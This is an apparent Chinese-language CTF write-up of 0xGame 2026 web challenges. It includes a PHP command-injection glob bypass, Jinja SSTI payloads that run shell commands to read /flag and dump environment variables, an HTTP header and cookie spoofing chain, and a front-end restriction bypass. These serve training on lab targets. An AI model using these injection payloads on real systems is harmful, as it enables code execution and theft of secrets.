# 0xgame方向的web题解（2026）

## 欢迎来到CTF的世界！

就是一个 CTF 的学习指南，通过浏览可以找到一个神秘的代码：

```
MHhHYW1le3dlbGNvbWVfdDBfdGhlX3cwcmxkX29mX0NURiF9
```

有点类似base64，所以直接解码：

```
0xGame{welcome_t0_the_w0rld_of_CTF!}
```

## ez_64

题目描述：64是什么，能吃吗？

打开容器后发现是一段 PHP 的代码：

```php
<?php
chdir(__DIR__);

if (isset($_GET['c'])) {
    $c = $_GET['c'];
    if (preg_match("#^[/?. fla64]*$#", $c)) {
        system($c);
    } else {
        die("no no no!");
    }
} else {
    highlight_file(__FILE__);
}
```

发现其构造比较简单，只需要用 GET 传入一个参数即可得到 flag。这段代码的核心在于`preg_match("#^[/?. fla64]*$#", $c)`他给出了一个白名单允许字符：`/ ? . 空格 f l a 6 4`但是没有其他字母，所以  cat ls 啥的不成立，但是`？`可以转义，可以匹配字符，并签只需要找到其目录即可。且给了 64 这俩个数字，结合题目猜测可能是一个 base64 的目录下，直接匹配一手：

```
?c=/???/????64 fla?.???
```

发现一个目录就匹配到了回显一串字符：

```
PD9waHAKJGZsYWcgPSAnMHhHYW1le2EyZTQxYTRmLTM5ZTUtNGEzMC05ZGExLTM2NTY2ZDIzMDM3 ZH0nOwo/Pgo=
解码后：
<?php
$flag = '0xGame{a2e41a4f-39e5-4a30-9da1-36566d23037d}';
?>
```

## 奶蛙的博客

题目描述：奶蛙写了个博客，记录了它每个大笑的瞬间~



> inex:什么是「美丽的汤」？好喝吗

打开容器发现是一堆的博客，尝试路径穿越后发现无法得到 flag。打开源码后发现`/static/hint.js` 里也重申了一遍：flag 经 gzip 压缩、base64 编码后按页拆碎。每页 `/page?id=N` 的正文里，可见块是 `<span class="flag-fragment">…</span>`，一篇一个 base64 字符（第 1 篇是 `H`，整体以 `H4sIAAAA…` 开头，正是 gzip 的 base64 头）。尝试使用脚本进行抓取每一个碎片：

```python
#!/usr/bin/env python3
# 0xGame2026 / 奶蛙的博客
# 思路：124 篇各藏一块 base64 碎片，按 id 拼接 -> base64 解码 -> gzip 解压 -> flag
import base64
import gzip
import html
import re
import subprocess
import sys
import urllib.request

BASE = "http://8000-d47a931d-6fe4-4fb4-9bd0-439be56a899a.challenge.ctfplus.cn"
ID_RE = re.compile(r'<span class="flag-fragment">(.*?)</span>', re.S)   # 真正的碎片
TAG_RE = re.compile(r"<[^>]+>")


def fetch(url: str) -> str:
    """先试 curl（本机 urllib 直连会超时），失败再退回 urllib。"""
    try:
        out = subprocess.run(
            ["curl", "-s", "--max-time", "20", url],
            capture_output=True, check=True, timeout=30,
        ).stdout
        if out:
            return out.decode("utf-8", "replace")
    except Exception:
        pass
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode("utf-8", "replace")


def fragment(html_text: str) -> str:
    """取出第 N 块碎片；先剥标签再解 HTML 实体（&#43; 之类）。"""
    m = ID_RE.search(html_text)
    if not m:
        return ""
    return html.unescape(TAG_RE.sub("", m.group(1))).strip()


def main() -> None:
    # 首页的“一共 124 篇”就是块数
    total = int(re.search(r"一共\s*(\d+)\s*篇", fetch(BASE)).group(1))

    parts = []
    for i in range(1, total + 1):
        parts.append(fragment(fetch(f"{BASE}/page?id={i}")))
        print(f"\r{len(parts)}/{total}", end="", file=sys.stderr)

    blob = "".join(parts)
    print(f"\n[*] 拼接长度 = {len(blob)}，开头 = {blob[:32]}...", file=sys.stderr)

    raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
    print(gzip.decompress(raw).decode())


if __name__ == "__main__":
    main()

```

运行后的结果：

```
124/124
[*]拼接长度 = 124，开头_= H4sIAAAAAAAA/wTAwQ2AMAgF0JXaADM4..
0xGame{n41w4_l4ugh5_cr4wl5_4nd_c0ll3ct5_3v3ry_fr4gm3nt_4cr055_th3_1nt3rn3t}
```

## 一切的开始

打开容器后让我们扫目录呢我们试着扫一下目录：

![alt text](photo/image-20261119121252295.png)

扫出来一个**robots.txt**的文件可疑，试着访问一下：

```
回显User-agent: *
Disallow: /inex233
# 访问inex233页面
```

访问一下：`请get传参aaa=flag`传参 aaa 后，要求请 `post传参bbb=flag`,继续传参回显：要带上sweet的小饼干

给`cookie`的值改为 sweet。传入`sweet=sweet`后继续      你必须来自127.0.0.1    利用Referer传入

返回「请 json 传参 web：flag」；注意必须是完整的 `http://127.0.0.1` 开头，裸写 `127.0.0.1` 不认。

把 Content-Type 设为 JSON，并在请求里同时带上 `bbb` 和 `web`：`{"bbb":"flag","web":"flag"}` 就返回 flag；这里 `bbb` 必须和 `web` 一起放在 JSON ，得到 flag。

```
0xGame{6eaafb82-8a44-4f96-9b54-5b38639b9d13}
```

## 渲染如呼吸一样简单

打开发现是一道典型的ssti的模版化注入，直接测试用 `{{7*7}}` 返回 `49`、`{{7*"7"}}` 返回 `7777777`，确认表达式被执行；`{{config}}` 还能拿到 `SECRET_KEY: render-preview-dev-key`，说明没有沙箱拦截。

然后试着直接读取 flag。

```
{__import__("os").popen("cat /flag").read()}
```

发现读不出来因为flag直接塞在了环境变量里面，所以怎么都不会拿到flag的。

```
{{lipsum.__globals__['os'].popen('env').read()}}
```

呢么看一下环境变量，发现里面直接就有flag。

```
KUBERNETES_SERVICE_PORT=449 KUBERNETES_PORT=1449 HOSTNAME=dep-a83505a4-fffc-484a-97b7-3341e57d7143-54c58fc7f7-ksgfb HOME=/home/ctf GPG_KEY=7169605F62C751356D054A26A821E680E5FA6305 PYTHON_SHA256=5c8462af5790baf43a321a1559dbe0db06d1be4300fb85fb53c40060668e548a WERKZEUG_SERVER_FD=3 KUBERNETES_PORT_443_TCP_ADDR=unix:///var/run/docker.sock PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin KUBERNETES_PORT_443_TCP_PORT=1449 KUBERNETES_PORT_443_TCP_PROTO= LANG=C.UTF-8 PYTHON_VERSION=3.12.14 KUBERNETES_SERVICE_PORT_HTTPS=449 KUBERNETES_PORT_443_TCP= KUBERNETES_SERVICE_HOST=unix:///var/run/docker.sock PWD=/app FLAG=0xGame{d78ac8d0-8a6e-4595-bac3-d381ab80c4a0}
```

## ATP代码实验

打开容器发现就是一个前端的禁用，不能复制并且快捷键都被禁用了，但是前端在怎么禁用也影响不到你后端，目的直接将那一大段的文字，复制到下面的框里应该就能拿到 flag。直接右上角打开设置，找到开发者工具。

（服务端 `/submit` 只校验 `code` 字段，拦粘贴、反调试全在前端 JS 里，直接 POST 参考代码就返回 `Accepted`）

直接hackbar post传参：

```
- URL：`http://5000-0dd4eef3-71de-4b8d-bf9e-e1a9b00b3ede.challenge.ctfplus.cn/submit`
- Method：`POST`
- Header：手动加一条 `Content-Type: application/json`
- Body / POST Data：粘贴上一步的 JSON 原文，
- 点 Execute / Send
```

或者直接在console，直接执行：

```js
fetch('/submit', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({code: document.getElementById('ref-code').textContent})
}).then(r => r.json()).then(console.log)

```

再或者直接：

```js
document.getElementById('code-editor').value = document.getElementById('ref-code').textContent
```

这时候就会发现代码已经在框里面了，然后直接提交，就拿到了 flag 。或者用 bp 也可以直接做。

```
0xGame{992c86c4-2965-4bf6-b652-c6e1874980f1}
```

## pollute the key

这俩个题都是关于 python 的沙箱逃逸和代码审计，由于本人还没有学习，所以先留着

## 漏风的沙箱

同上
